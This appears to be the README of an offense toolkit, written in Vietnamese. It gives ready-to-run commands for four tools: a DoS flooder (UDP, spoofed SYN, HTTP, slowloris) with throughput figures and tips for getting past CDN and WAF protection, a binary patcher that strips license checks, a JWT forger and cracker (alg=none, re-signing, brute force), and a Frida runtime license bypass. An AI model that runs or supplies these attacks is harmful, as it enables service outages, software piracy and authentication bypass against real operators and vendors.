# lab — offense toolkit

Bốn file, không dependency ngoài (trừ `pefile` + `capstone` cho PE work).

## flood.py — multi-vector DoS

```
udp         UDP datagram flood
syn         TCP SYN flood, raw socket (cần Administrator)
http        HTTP flood, asyncio, keep-alive
slowloris   giữ socket bằng header dở dang
mix         udp + syn + http cùng lúc
```

Ví dụ:

```powershell
D:\python\python.exe flood.py udp 10.0.0.5 53 -t 8 -d 30 -s 1400
D:\python\python.exe flood.py syn 10.0.0.5 443 -t 4 -d 30 --spoof
D:\python\python.exe flood.py http 10.0.0.5 80 -c 200 -d 60 --rand-path --keepalive
D:\python\python.exe flood.py slowloris 10.0.0.5 80 -c 500 -d 120 --refresh 10
D:\python\python.exe flood.py mix 10.0.0.5 80 -t 4 -c 100 -d 60
```

Đo thật trên loopback (máy này): UDP ~411k pkt/s với 4 thread, HTTP ~14k req/s
với 20 connection keep-alive. Qua mạng thật thì phụ thuộc đường truyền + target.

## pe_license_patch.py — bỏ check license tĩnh trên PE

```powershell
# tìm chuỗi + xref + func start
python pe_license_patch.py app.exe find --grep license,trial,invalid,expired --xrefs

# force hàm verify trả true / false
python pe_license_patch.py app.exe ret --rva 0x1a2b0 --value 1
python pe_license_patch.py app.exe ret --rva 0x1a2b0 --value 0

# xoá một block check
python pe_license_patch.py app.exe nop --rva 0x1c4d0 --len 12

# ép nhánh "invalid" nhảy sang "valid"
python pe_license_patch.py app.exe jmp --rva 0x1c4e0 --target 0x1c520

# xem disasm quanh RVA
python pe_license_patch.py app.exe disasm --rva 0x1a2b0 --len 80 --from-start

# trả bản gốc
python pe_license_patch.py app.exe restore
```

Backup tự động: `<file>.licpatch_orig`.

Quy trình thực tế: `find --xrefs` → `disasm --from-start` quanh func start → xác
định lệnh `test al,al / jz` hoặc `call verify` → patch `ret` (nếu verify trả bool)
hoặc `jmp` (nếu muốn giữ nguyên flow).

## jwt_forge.py — tấn công JWT

```powershell
python jwt_forge.py decode <token>

# alg=none, sửa claim
python jwt_forge.py none <token> --set admin=true --set sub=1

# alg=none nhưng header ghi HS256 + signature rỗng (một số parser coi là empty key)
python jwt_forge.py none <token> --alg HS256 --empty-key --set admin=true

# ký lại bằng secret biết trước
python jwt_forge.py sign <token> --secret s3cr3t --set admin=true

# crack HS256 offline
python jwt_forge.py brute <token> --wordlist rockyou.txt --mutate
```

## frida_license_bypass.js — bypass runtime, không sửa file

Sửa `CONFIG` ở đầu file:

- `module` + `offset` (RVA) hoặc `pattern` (`48 89 5C 24 ?? ...`)
- `mode`: `bool` | `tuple` | `patch`
- `forcedReturn`: 1 = valid

```powershell
frida -l frida_license_bypass.js -n app.exe
frida -l frida_license_bypass.js -p 1234
```

## Ghi chú kỹ thuật

- `syn` cần raw socket → chạy elevated. `--spoof` random source IP.
- Capture để verify: Wireshark / `tcpdump -i any 'tcp[tcpflags] & tcp-syn != 0'`.
- HTTP flood giữ keep-alive sẽ nhanh hơn nhiều so với mở connection mới mỗi request.
- Với target có CDN/WAF, volumetric thường bị hấp thụ; app-layer (HTTP/slowloris)
  hiệu quả hơn nhưng cần đúng path/header mà backend thật sự xử lý.
